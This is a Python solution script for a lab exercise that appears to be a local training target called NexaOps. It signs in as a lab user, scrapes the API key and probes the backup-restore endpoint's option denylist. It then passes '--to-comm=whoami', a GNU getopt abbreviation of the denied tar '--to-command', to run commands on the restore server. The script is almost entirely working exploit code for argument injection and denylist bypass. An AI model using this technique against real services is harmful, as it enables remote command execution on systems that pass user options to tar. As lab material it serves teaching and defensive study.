#!/usr/bin/env python3
"""Lab 41 solution: restore options past an option denylist (GNU getopt abbreviations).

Signs in as marcus.chen, copies the API key from My account, lists the backup archives, finds out how the restore
policy and tar treat an option name (the ambiguity error lists the full names), then restores an archive with
--to-comm=whoami, an abbreviation of the denied --to-command. Standard library only.

    python3 solve.py [--url http://127.0.0.1:8480]
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

USER = "marcus.chen"
PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


class NexaOps:
    def __init__(self, url):
        self.url = url.rstrip("/")
        self.web = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.key = ""

    def sign_in(self, user, password):
        page = self.web.open(f"{self.url}/login", timeout=30).read().decode()
        token = re.search(r'name="csrf_token"\s+value="([^"]+)"|name="csrf-token" content="([^"]+)"', page)
        form = urllib.parse.urlencode({"username": user, "password": password,
                                       "csrf_token": next(g for g in token.groups() if g)}).encode()
        self.web.open(f"{self.url}/login", form, timeout=30)
        account = self.web.open(f"{self.url}/account", timeout=30).read().decode()
        match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
        if not match:
            fail(f"could not sign in as {user}")
        self.key = match.group(1)

    def api(self, method, path, body=None):
        request = urllib.request.Request(f"{self.url}{path}", method=method,
                                         data=None if body is None else json.dumps(body).encode(),
                                         headers={"Authorization": f"Bearer {self.key}",
                                                  "Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(request, timeout=60) as response:
                return response.status, json.loads(response.read() or b"{}")
        except urllib.error.HTTPError as exc:
            return exc.code, json.loads(exc.read() or b"{}")


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    args = parser.parse_args()

    nx = NexaOps(args.url)
    nx.sign_in(USER, PASSWORD)
    print(f"[+] signed in as {USER}, API key {nx.key[:13]}…")

    status, listing = nx.api("GET", "/api/v2/backups/operations/archives")
    if status != 200 or not listing.get("archives"):
        fail(f"could not list the backup archives: {status} {listing}")
    archive = listing["archives"][-1]["archive"]
    print(f"[+] backup set operations, archive {archive}")

    def restore(options):
        return nx.api("POST", "/api/v2/backups/operations/restores", {"archive": archive, "options": options})

    # 1. The policy refuses the option we want by name ...
    status, body = restore(["--to-command=whoami"])
    print(f"[+] --to-command=whoami -> {status}: {body.get('error', {}).get('message')}")
    # 2. ... but it lets an option name through that tar cannot resolve, and tar's error names the candidates.
    status, body = restore(["--to"])
    message = body.get("error", {}).get("message", "")
    if "is ambiguous" not in message:
        fail(f"--to was not handed to tar: {status} {message}")
    print(f"[+] --to -> {message}")
    # 3. GNU getopt accepts any unambiguous abbreviation: --to-comm is --to-command, and it is not on the denylist.
    status, body = restore(["--to-comm=whoami"])
    if status != 201:
        fail(f"--to-comm=whoami was refused: {status} {body.get('error', {}).get('message')}")
    print(f"[+] --to-comm=whoami -> {status}, tar piped {len(body.get('output', []))} files to whoami:")
    for line in body.get("output", []):
        print(f"    {line}")
    if "svc-agent" not in body.get("output", []):
        fail("whoami did not run")
    print("[+] whoami ran on restore-api-01 — lab solved")


if __name__ == "__main__":
    main()
